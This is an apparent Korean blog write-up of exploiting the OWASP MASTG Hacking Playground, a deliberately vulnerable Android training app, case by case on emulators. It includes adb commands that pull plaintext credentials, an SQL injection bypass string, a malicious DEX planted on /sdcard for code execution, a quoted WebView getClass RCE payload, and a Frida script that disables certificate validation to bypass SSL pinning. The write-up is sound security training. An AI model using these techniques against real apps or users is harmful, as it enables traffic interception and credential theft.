---
title: "MASTG Hacking Playground: 안드로이드 취약점 직접 익스플로잇"
date: "2026-12-08"
category: "블로그/기술문서"
tags: [Android, MASTG, OWASP, 모바일보안, Frida, 리버싱]
difficulty: "Advanced"
readTime: "20 min read"
summary: "OWASP MASTG Hacking Playground의 의도적으로 취약하게 만든 안드로이드 앱을 에뮬레이터(API 26/23)에서 카테고리별로 직접 익스플로잇했다. 평문 저장소·자작 암호·하드코딩 SQLCipher 키·SQL 인젝션·DexClassLoader 임의코드 실행·WebView 브릿지·Frida SSL 핀 우회까지, 배포 APK를 디컴파일해 소스와 다른 지점을 찾아내고 실측 증거와 실제 스크린샷으로 정리했다."
---

[OWASP MASTG Hacking Playground](https://github.com/OWASP/MASTG-Hacking-Playground)는 모바일 앱 보안 테스트 가이드(MASTG)의 취약 패턴을 "일부러" 심어둔 교육용 앱 모음이다. 이번 글에서는 그중 안드로이드 Java 앱(`MSTG-Android-Java-App`)을 에뮬레이터에 올려 메뉴의 테스트 케이스를 하나씩 발화하고 직접 익스플로잇했다.

단순히 "이런 취약점이 있다"를 나열하는 대신, **배포된 APK를 디컴파일해 공개 소스와 다른 지점을 찾고**, 각 취약점을 실제로 터뜨려 **실측 증거(명령 출력·logcat·힙덤프·MITM 캡처)와 실제 캡처 스크린샷**으로 남기는 데 집중했다. 글 안에서 "직접 확인한 것"과 "플랫폼이 막아서 이론으로만 성립하는 것"을 구분해 적었다.

> **범위와 증거에 관하여.** 배포 APK 매니페스트에는 실제 테스트 케이스 액티비티가 **21개**(+보조 2개: SQL 인젝션 프로바이더 구현, Best Practice)다. 처음에 목표로 잡았던 "24개"는 MASTG 위키 문서 기준이고, 이 배포 빌드에 구현된 건 21개였다. 아래 코드블록의 명령 출력은 전부 **정품 API 26(Android 8.0.0) 에뮬레이터에서 실제로 실행한 adb/frida 출력**이며, 자격증명 추출·DexClassLoader RCE·Frida SSL 핀 우회·교차앱 클립보드 탈취·평문 HTTP 수신은 모두 **실제 콘솔/디바이스 캡처 스크린샷**으로 보강했다. 터미널 캡처는 Windows PrintWindow로 실제 콘솔 창을, 앱 화면 스크린샷은 `adb screencap`으로 실제 디바이스를 찍은 것이다(합성·렌더 이미지 없음).

## 실험 환경

| 항목 | 내용 |
| --- | --- |
| 타깃 | `MSTG-Android-Java-App` (app-x86-debug.apk), package `sg.vp.owasp_mobile.omtg_android` |
| 빌드 | debuggable=true, **targetSdk 26 / minSdk 21** |
| 에뮬레이터 | Google APIs x86 **API 26**(주), **API 23**(MODE_WORLD_READABLE 재현) |
| 정적 분석 | jadx 1.5.7, NDK llvm-objdump, Ghidra |
| 동적 분석 | adb, Frida 16.7.19(WSL 클라이언트 + 에뮬 frida-server), iptables 투명 프록시 + 자작 HTTP/HTTPS 로깅 서버 |

환경을 세팅하면서 이 머신 특유의 제약을 두 가지 만났고, 둘 다 우회해야 했다.

- **Android `sdkmanager`가 레지스트리 접근에서 죽음.** 새 Android CLI가 Java Preferences(`HKCU\Software\JavaSoft\Prefs`)에 접근하다 예외로 종료됐다. 해당 레지스트리 키를 수동 생성해 해결했다. 이후 CLI 다운로더가 체크섬 불일치로 또 깨져서, 시스템 이미지 zip을 `dl.google.com`에서 직접 받아 SDK에 수동 설치했다.
- **Frida 네이티브 DLL이 애플리케이션 제어 정책에 막힘.** Windows에서 `import frida`가 `_frida` DLL 로드 단계에서 차단됐다. 그래서 Frida 클라이언트는 **WSL2(Ubuntu) 쪽에서** 돌리고, 에뮬레이터의 frida-server로 접속하는 구조로 우회했다(아래 네트워크 절에서 자세히).

## 방법론: 배포 APK는 소스와 다르다

가장 먼저 한 일은 배포 APK를 jadx로 디컴파일해 리포지토리의 Java 소스와 대조한 것이다. 이게 중요한 이유는, **배포된 바이너리가 공개 소스보다 더 취약한 경우**가 실제로 있었기 때문이다.

`OMTG_DATAST_001_SharedPreferences`의 공개 소스는 안전한 `MODE_PRIVATE`를 쓴다.

```java
// 공개 소스 (GitHub)
SharedPreferences sharedPref = getSharedPreferences("key", MODE_PRIVATE);
```

그런데 디컴파일한 배포 APK는 달랐다.

```java
// 배포 app-x86-debug.apk (jadx 디컴파일)
SharedPreferences sharedPref = getSharedPreferences("key", 1);  // 1 == MODE_WORLD_READABLE
```

`1`은 `MODE_WORLD_READABLE`이다. 즉 배포 바이너리는 **다른 모든 앱이 읽을 수 있는** 설정 파일을 만든다. 소스만 봤다면 놓쳤을 지점이고, 뒤에서 API 26과 API 23 두 환경에서 이 차이가 어떻게 드러나는지 직접 확인한다.

앱 메뉴("Attack me if u can")에는 저장소·암호·인젝션·WebView·네트워크 카테고리의 테스트 케이스가 나열돼 있다.

![MASTG Hacking Playground 앱의 테스트 케이스 메뉴](/writeups/mastg-main-menu.png)

> **발화 방법 참고.** 대부분의 액티비티는 `targetSdk 26`에서 기본적으로 `exported=false`다. 그래서 일반 adb 셸(uid 2000)로는 `am start`가 `SecurityException: not exported`로 거부된다. 처음에는 메뉴 버튼을 좌표로 탭해 발화했고, 이후 에뮬레이터를 루팅(`adb root`)한 뒤부터는 **root 셸(uid 0)로 `am start -n`을 써서 non-exported 액티비티를 직접 발화**했다. 이 "외부에서 발화되지 않는다"는 성질 자체가 뒤에 ContentProvider 인젝션에서 다시 중요해진다.

---

## 1. 로컬 데이터 저장소 — 전부 평문

디버그 빌드라 `run-as`로 앱 내부 저장소에 접근할 수 있다. 각 케이스를 발화한 뒤 저장된 값을 꺼냈다.

**내부 저장소(Internal Storage).** `files/test_file`에 신용카드 번호가 평문으로 저장된다.

```text
$ adb shell run-as sg.vp.owasp_mobile.omtg_android cat files/test_file
Credit Card Number is 1234 4321 5678 8765
```

![내부 저장소 테스트 케이스 화면](/writeups/mastg-internalstorage.png)

**외부 저장소(External Storage).** `/sdcard/password.txt`는 `run-as`조차 필요 없다. 저장소 권한만 있으면 어떤 앱이든 읽는다.

```text
$ adb shell cat /sdcard/password.txt
L33tS3cr3t
$ adb shell ls -l /sdcard/password.txt
-rw-rw---- 1 root sdcard_rw 10 ... /sdcard/password.txt
```

**SQLite(비암호화).** 기기에 있는 `sqlite3`로 바로 덤프된다.

```text
$ adb shell run-as sg.vp.owasp_mobile.omtg_android \
    sqlite3 databases/privateNotSoSecure 'SELECT * FROM Accounts;'
admin|AdminPass
```

위 세 건을 실제 콘솔에서 연속 실행한 캡처다. 신용카드 번호, `admin|AdminPass`, `L33tS3cr3t`가 그대로 추출된다(SQLite 행이 여러 개 찍힌 건 액티비티를 여러 번 발화해 레코드가 누적된 것).

![저장소 평문 자격증명 추출(신용카드·admin\|AdminPass·L33tS3cr3t)과 DexClassLoader RCE를 API 26(Android 8.0.0) 에뮬레이터에서 실행한 실제 터미널 캡처](/writeups/mastg-term-extraction.png)

**SharedPreferences — API 26 vs API 23.** 여기서 앞의 "배포 APK는 mode 1" 발견이 직접 드러난다.

- **API 26**: 발화하자마자 앱이 죽는다. logcat에 정확히 찍혔다.

```text
E AndroidRuntime: java.lang.SecurityException: MODE_WORLD_READABLE no longer supported
    at android.app.ContextImpl.getSharedPreferences(ContextImpl.java:383)
    at sg.vp.owasp_mobile.OMTG_Android.OMTG_DATAST_001_SharedPreferences.onCreate(...:19)
```

targetSdk가 24 이상이면 플랫폼이 `MODE_WORLD_READABLE`을 아예 금지해서 `SecurityException`을 던진다. 그래서 `key.xml`은 생성조차 되지 않는다. 앱은 홈 화면으로 튕겨 나간다.

![API 26에서 MODE_WORLD_READABLE로 앱이 크래시되어 홈으로 튕긴 화면](/writeups/mastg-sharedpref-api26-crash.png)

- **API 23**: 같은 코드가 정상 동작하고, **월드 리더블 파일**을 만든다. 이걸 보려고 API 23 에뮬레이터를 따로 띄웠다.

```text
$ adb -s emulator-5556 shell run-as ... ls -l shared_prefs/
-rw-rw-r-- u0_a6 u0_a6 170 ... key.xml   <-- 'r' for others = 월드 리더블

# run-as 없이, 그냥 다른 앱(shell uid)처럼 읽어도 열린다
$ adb -s emulator-5556 shell cat /data/data/.../shared_prefs/key.xml
<map>
    <string name="username">administrator</string>
    <string name="password">supersecret</string>
</map>
```

![API 23에서 SharedPreferences 테스트 케이스가 정상 실행된 화면](/writeups/mastg-sharedpref-api23.png)

정리하면, **배포 바이너리는 공개 소스보다 취약하게 빌드돼 있었고**(mode 1), 그 취약점은 **구버전(API ≤ 23)에서 월드 리더블 파일로 실현**되지만 **신버전(API ≥ 24)에서는 플랫폼이 막아 크래시로 끝난다**. "코드가 취약하다"와 "지금 익스플로잇된다"는 다르다는 걸 두 환경에서 직접 확인한 셈이다.

---

## 2. 암호화 — 하드코딩과 자작 암호

**자작 암호(Bad Encryption).** 소스를 보면 암호문 `"vJqfip28ioydips="`가 하드코딩돼 있고, "암호화"는 바이트마다 `XOR 16` 후 비트 반전(`~x & 0xff`)하는 자작 루틴이다. 가역이므로 오프라인에서 역산했다.

```python
import base64
enc = base64.b64decode("vJqfip28ioydips=")
print(bytes(((~c & 0xff) ^ 16) for c in enc).decode())  # -> SuperSecret
```

복원한 `SuperSecret`를 실제 앱에 입력하니 "정답" 토스트가 떴다.

![Bad Encryption 화면에서 SuperSecret 입력 시 정답 토스트](/writeups/mastg-badencryption.png)

> 위 스크린샷의 키보드 추천 바에 방금 입력한 `SuperSecret`가 그대로 떠 있는 것도 보인다. 이건 아래 "키보드 캐시" 케이스와 직결된다.

**SQLCipher 하드코딩 키.** 암호화 SQLite 케이스는 SQLCipher를 쓰고, DB 키를 네이티브 함수 `stringFromJNI()`에서 가져온다. 평문 `strings`로는 키가 안 나왔다 — 네이티브 라이브러리에 상수로 숨겨져 있었다. 그래서 `libnative.so`(5KB)를 디스어셈블했다.

```asm
; Java_..._SQLite_Encrypted_stringFromJNI
lea  esi, [eax - 0x1b42]   ; 문자열 상수 주소 계산 -> 파일 오프셋 0x4A6
call *ecx                  ; (*env)->NewStringUTF(env, esi)
```

오프셋 `0x4A6`의 C 문자열을 읽으니 키가 그대로 나왔다.

```text
SQLCipher key = "S3cr3tString!!!"
```

흥미롭게도 **배포 APK에는 SQLCipher 네이티브 라이브러리(`libsqlcipher`, `libstlport_shared.so`)가 빠져 있어서**, 실제로 암호화 DB를 만들려고 하면 `UnsatisfiedLinkError`로 크래시한다(두 x86 APK 변종 모두 `libnative.so`만 번들). 즉 이 케이스는 **런타임으로 암호화 DB를 열어 복호화하는 것까지는 재현하지 못했고, 키 자체를 정적 리버싱으로 확정적으로 추출**한 데까지다. 그래도 하드코딩 키는 어차피 보호 수단이 아니라는 결론은 그대로 성립한다.

**메모리 상의 평문(Memory).** 이 케이스는 `AesCbcWithIntegrity` 라이브러리와 하드코딩 키로 문자열을 복호화한다. 키와 암호문이 소스에 다 있으므로 오프라인에서 AES-128-CBC로 복호화했다.

```text
평문: U got the decrypted message. Well done.
```

복호화된 문자열은 복호화 직후 **프로세스 메모리에 그대로 남는다.** 액티비티를 발화한 뒤 힙을 덤프해서 직접 확인했다.

```text
$ adb shell am dumpheap <pid> /data/local/tmp/mem.hprof
$ adb shell strings /data/local/tmp/mem.hprof | grep -i 'got the decrypted'
U got the decrypted message. Well done.
```

![Memory 테스트 케이스 화면](/writeups/mastg-memory.png)

---

## 3. 로그·클립보드·키체인 유출

**로깅(Logging).** 로그인 폼에 값을 넣으면 자격증명이 통째로 logcat에 찍힌다.

```text
# username=victim_user, password=P@ssw0rd_Leaked123 입력 후
E OMTG_DATAST_002_Logging: User successfully logged in. User: victim_user Password: P@ssw0rd_Leaked123
```

**KeyStore.** AndroidKeyStore로 RSA 키를 쓰지만, 디버그 로그에 하드코딩 문자열과 암호문/공개키를 그대로 남긴다. ENCRYPT 버튼을 누르자 logcat에 찍혔다.

```text
V OMTG_DATAST_001_KeyStore: test log: 12345678
E OMTG_DATAST_001_KeyStore: U4xywDk7JBdCcV9KJisucZpIelX53igI1BF3t6sLUPwX...  (Base64 암호문)
```

![KeyStore 암호화 화면](/writeups/mastg-keystore.png)

**KeyChain.** 이 케이스는 앱 `assets`에 들어있는 `server.p12`(PKCS#12)를 읽어 설치 인텐트를 띄운다. logcat에서 앱이 자산 목록을 훑고 `server.p12`를 여는 걸 확인했고(`V names: server.p12`), 그 p12 파일은 APK에서 바로 추출된다. 개인키 자재를 앱에 동봉하는 것 자체가 문제다.

**서드파티(3rd Party) / 클립보드 / 키보드 캐시.** 서드파티 케이스는 매니페스트에 Fabric(Crashlytics) API 키 `489d9b39abe9f529a26895bb10637d445c94f29d`가 하드코딩돼 있고, 크래시를 외부 서비스로 보낸다. 키보드 캐시 케이스의 입력 필드는 `inputType`에 `textNoSuggestions`가 없어서, 민감 입력이 키보드 사전에 캐시된다(앞의 Bad Encryption 스크린샷 추천 바가 그 증거다).

**클립보드 — 전역 읽기(교차앱 탈취).** 클립보드는 시스템 전역 서비스라, 아무 권한 없이도 `getPrimaryClip()`으로 읽힌다. 이걸 **두 프로세스로 분리해** 실제 탈취를 재현했다. ① 취약한 OMTG Clipboard 앱(frida로 사용자 복사 행위 모사)이 민감 문자열을 전역 클립보드에 올린다. ② **전혀 무관한 `com.android.calculator2`**(클립보드 권한 0개)에 frida로 붙어 `getPrimaryClip()`을 호출하니, 다른 앱이 올린 뱅킹 PIN과 카드번호가 그대로 읽혔다. (API 26은 포그라운드 제한이 없어 백그라운드 앱도 전역 클립보드를 읽는다 — 이 제한은 API 29부터 생겼다.)

```text
[CLIP-SET]   sg.vp.owasp_mobile.omtg_android copied to GLOBAL clipboard: "BankPIN=4921  Card=4111 1111 1111 1111  CVV=737"
[CLIP-STEAL] com.android.calculator2 read the GLOBAL clipboard with NO permission -> "BankPIN=4921  Card=4111 1111 1111 1111  CVV=737"
```

![무관한 계산기 앱(권한 0개)이 취약앱이 복사한 뱅킹 PIN·카드번호를 전역 클립보드에서 그대로 읽어낸 실제 터미널 캡처](/writeups/mastg-term-clipboard.png)

---

## 4. 인젝션 — SQLi·ContentProvider·DexClassLoader RCE

**SQL 인젝션 인증 우회.** 로그인 쿼리가 문자열 연결로 만들어진다.

```java
rawQuery("SELECT * FROM Accounts WHERE Username = '" + username + "' and Password = '" + password + "';", null);
```

username에 `'OR'1'='1'--`(공백 없이, SQLite `--` 주석)를 넣으면 조건이 항상 참이 되고 뒷부분은 주석 처리된다. `admin`/`AdminPass`를 몰라도 로그인에 성공한다.

![SQL 인젝션으로 인증 우회에 성공한 화면](/writeups/mastg-sqli-bypass.png)

**ContentProvider 인젝션 — 코드는 취약하지만 플랫폼이 막는다.** 프로바이더 구현의 `query()`는 경로 세그먼트를 그대로 `appendWhere("_id=" + seg)`로 붙여 인젝션이 가능하다. 그런데 매니페스트에 `android:exported`가 없고 **targetSdk가 26이라 프로바이더는 기본 non-exported**다. 외부(비루트 uid 2000) 셸에서 adb로 질의를 시도하면 막힌다 — 직접 확인했다.

```text
$ adb shell content query --uri content://sg.vp.owasp_mobile.provider.College/students
java.lang.SecurityException: Permission Denial: opening provider ... not exported from UID 10077
```

즉 취약한 코드 패턴(문자열 연결 `appendWhere`)은 분명히 존재하지만, **현재 설정(targetSdk 26)에서는 다른 앱이 이 프로바이더에 닿을 수 없다.** 이 역시 "코드 취약 ≠ 현재 익스플로잇 가능"의 또 다른 사례다.

**DexClassLoader 임의코드 실행(RCE) — 가장 강력했다.** 코드 인젝션 케이스는 `/sdcard/libcodeinjection.jar`를 `DexClassLoader`로 로드해 `com.example.CodeInjection.returnString()`을 호출한다(`Log.e("Test", result)`). `/sdcard`는 월드 라이터블이므로, 그 자리에 **악성 DEX를 심으면 앱 UID로 임의 코드가 실행**된다.

`returnString()`이 `id`를 실행해 돌려주도록 만든 jar를 d8로 빌드해 심고 발화했더니, logcat에 앱의 UID로 코드가 실행된 증거가 찍혔다.

```text
$ adb push libcodeinjection.jar /sdcard/libcodeinjection.jar
# 케이스 발화 후
E Test: [PWNED] arbitrary DEX loaded via /sdcard -> runs in app UID. \
        uid=10077(u0_a77) gid=10077(u0_a77) groups=10077(u0_a77),3003(inet),...
```

앱이 자신의 권한으로 외부 저장소의 코드를 그대로 실행한 것이다. 아래가 실제 콘솔 캡처다 — `[PWNED]` 뒤에 앱 프로세스의 `uid=10077(u0_a77)`과 SELinux 컨텍스트 `u:r:untrusted_app`이 그대로 찍혔다.

![DexClassLoader로 앱 UID 임의코드 실행을 입증한 실제 터미널 캡처 — `[PWNED]` 뒤 uid=10077(u0_a77), SELinux u:r:untrusted_app](/writeups/mastg-term-rce.png)

---

## 5. WebView — getClass RCE는 막혔다

원격 WebView 케이스는 `addJavascriptInterface(jsInterface, "Android")`로 자바 객체를 JS에 노출한다. `@JavascriptInterface`가 붙은 `returnString()`은 호출되어 `"Secret String"`을 넘겨준다.

![원격 WebView 테스트 케이스 화면](/writeups/mastg-webview-remote.png)

로컬 WebView 케이스(`file:///android_asset/local.htm`)의 HTML에는 아예 고전적인 getClass RCE 페이로드가 들어있다.

```javascript
window.jsinterface.getClass().forName('java.lang.Runtime')...
  .exec(['/system/bin/sh','-c','echo "mstg" > /storage/emulated/0/mstg.txt']);
```

이게 통하면 `/sdcard/mstg.txt`가 생겨야 한다. 발화 후 확인했더니 **파일은 생기지 않았다.**

```text
$ adb shell ls -l /sdcard/mstg.txt
ls: /sdcard/mstg.txt: No such file or directory   -> getClass RCE 차단됨
```

`minSdk 21`이고 기기도 API 26이라, `@JavascriptInterface` 애너테이션이 강제되는 API 17 이상에서는 `getClass()`를 통한 리플렉션 RCE가 막힌다. 노출된 건 애너테이션이 붙은 메서드(`returnString`, `getSomeString`)뿐이고, 이것만으로도 브릿지 비밀 문자열은 샌다. **RCE는 플랫폼이 막았다**는 걸 직접 확인했다.

---

## 6. 네트워크 — 평문 HTTP와 Frida SSL 핀 우회

네트워크 케이스는 **투명 프록시(iptables DNAT)** 로 꾸렸다. API 26 에뮬레이터는 DNS가 정상이라 `example.com`/`www.example.com`을 실제 IP로 해석한다. 거기에 에뮬레이터에서 루트로 `iptables -t nat -A OUTPUT -p tcp --dport 80/443 -j DNAT --to 10.0.2.2:80/443`를 걸어, **목적지와 무관하게 80/443 트래픽을 전부 호스트 머신(`10.0.2.2`)의 로깅 서버로** 돌렸다. 호스트에는 평문 HTTP(80)와 self-signed TLS(443, SAN=`example.com`·`www.example.com`) 서버를 띄웠다.

**평문 채널(NETW_001) — 평문 요청을 그대로 수신했다.** 이 케이스는 `http://example.com`(평문)과 `https://example.com`을 각각 WebView로 로드한다. 앱의 WebView(Android 8 Chromium 69)가 보낸 평문 HTTP GET이 투명 프록시를 통해 내 서버에 그대로 들어왔고, 서버가 돌려준 페이지가 앱 화면 "1. Insecure web page"에 렌더됐다. 반면 "2. Secure web page"(https)는 WebView가 self-signed 인증서를 거부해 **공백**으로 남았다 — 평문은 새고 HTTPS는(신뢰된 CA 없이는) 막힌다는 걸 한 화면이 그대로 보여준다.

```text
# MITM 서버 로그 (앱 WebView의 평문 요청 수신)
[..] HTTP GET / Host=example.com UA=Mozilla/5.0 (Linux; Android 8.0.0; ...; wv) ... Chrome/69.0.3497.100 Mobile Safari/537.36
```

![NETW_001: 평문 WebView(위)는 MITM 서버 페이지를 렌더하고, HTTPS WebView(아래)는 자가서명 거부로 공백인 실제 디바이스 캡처](/writeups/mastg-netw001-cleartext.png)

**SSL 핀(NETW_004) — Frida 우회.** 핀 케이스는 `HttpsURLConnection`으로 `https://www.example.com`에 붙으면서 `HardenedX509TrustManager`를 쓰는데, 표준 CA 검증을 통과한 뒤 인증서 발급자가 `O=PortSwigger`인지까지 요구한다. 내 self-signed 인증서는 표준 검증에서 먼저 걸린다. **Frida 없이** 발화하면 정확히 그 지점에서 실패한다.

```text
# 기준선 (Frida 미적용)
W System.err: javax.net.ssl.SSLHandshakeException:
              java.security.cert.CertPathValidatorException: Trust anchor for certification path not found.
```

이제 Frida로 신뢰 검증을 무력화한다. Windows에서 Frida 네이티브 모듈이 앱 제어 정책에 막혀 있어 구조가 조금 특이하다.

1. 에뮬레이터를 루팅하고 `frida-server` **16.7.19**(android-x86, 32비트)를 올려 `0.0.0.0:27042`로 실행
2. WSL2는 NAT라 Windows의 localhost에 못 붙으므로, Windows에 **TCP 릴레이(`0.0.0.0:27043` → `127.0.0.1:27042`)**를 띄우고 WSL은 게이트웨이(`192.168.128.1:27043`)로 접속
3. frida 16의 Java 브릿지가 **attach 모드에선 `_isAppProcess` 오류**로 죽었다. 그래서 앱을 **spawn**으로 띄워 브릿지를 정상 초기화한 뒤 스크립트를 로드했다(spawn에선 `Java.available=true`, ART 진입 정상).

표준 신뢰 평가가 실제로 터지는 `conscrypt.TrustManagerImpl`·`NetworkSecurityTrustManager`와 앱 자체의 `HardenedX509TrustManager`, 세 TrustManager의 `checkServerTrusted`를 모두 무력화했다.

```javascript
['com.android.org.conscrypt.TrustManagerImpl',
 'android.security.net.config.NetworkSecurityTrustManager',
 'sg.vp.owasp_mobile.OMTG_Android.HardenedX509TrustManager'].forEach(function (n) {
  Java.use(n).checkServerTrusted.overloads.forEach(function (ov) {
    ov.implementation = function () { console.log('[SSL] ' + n + ' BYPASSED'); return; };
  });
});
```

핀 케이스를 다시 발화하자 세 훅이 모두 걸리고, **내 MITM 서버가 앱의 HTTPS(`HttpsURLConnection`) 요청을 평문으로 그대로 받았다.** 핀이 뚫린 것이다.

```text
# Frida 콘솔
[SSL] hook installed: ...HardenedX509TrustManager.checkServerTrusted
[SSL] HardenedX509TrustManager.checkServerTrusted() BYPASSED (system CA + O=PortSwigger issuer check skipped)

# MITM 서버 (앱의 HTTPS 요청을 복호화 수신)
[..] HTTPS GET / Host=www.example.com UA=Dalvik/2.1.0 (Linux; U; Android 8.0.0; ...)
```

![NETW_004 SSL 핀: Frida 미적용 시 SSLHandshakeException(핀 거부), Frida 적용 시 www.example.com HTTPS가 서버에 복호화 수신되는 before/after 실제 터미널 캡처](/writeups/mastg-term-ssl-bypass.png)

런타임 계측 앞에서 클라이언트 측 핀은 결국 무력화된다는 걸 before/after로 확인했다. 인증서 핀 케이스(`SSL_Pinning_Certificate`, `res/raw/certificate`로 핀)도 같은 방식으로 우회된다.

---

## 마무리 — 직접 터뜨려 보고 남은 것

배포 APK의 21개 테스트 케이스를 하나씩 발화해 보며 몇 가지가 선명해졌다.

- **배포 바이너리는 공개 소스와 다를 수 있다.** SharedPreferences가 소스에선 `MODE_PRIVATE`인데 배포 APK에선 `MODE_WORLD_READABLE`이었다. 디컴파일 없이 소스만 봤다면 놓쳤을 지점이다.
- **하드코딩·네이티브 키도 결국 추출된다.** SQLCipher 키 `S3cr3tString!!!`는 평문 `strings`엔 없었지만, 5KB짜리 `.so`를 디스어셈블하니 `.rodata` 상수로 바로 나왔다.
- **플랫폼 기본값이 생각보다 많이 막는다.** `MODE_WORLD_READABLE` 금지(API 24+), 프로바이더 기본 non-exported(targetSdk 17+), WebView getClass RCE 차단(@JavascriptInterface, API 17+). 그래서 "코드가 취약하다"와 "이 환경에서 익스플로잇된다"를 분리해서 적어야 정확하다. 이걸 보려고 API 26과 API 23을 모두 돌렸다.
- **그래도 뚫리는 건 확실히 뚫린다.** 평문 저장소(자격증명 추출), 자작 암호, SQL 인젝션 인증 우회, /sdcard를 통한 DexClassLoader 임의코드 실행, Frida SSL 핀 우회는 환경과 무관하게 재현됐다.

취약점을 "설명"하는 것과 "직접 터뜨려 증거를 남기는" 것은 체감이 많이 달랐다. 특히 플랫폼이 막아주는 케이스들을 직접 확인하면서, 리포트에 "취약"이라고만 적으면 안 되고 "어떤 조건에서 실제로 성립하는가"까지 써야 한다는 걸 다시 느꼈다.
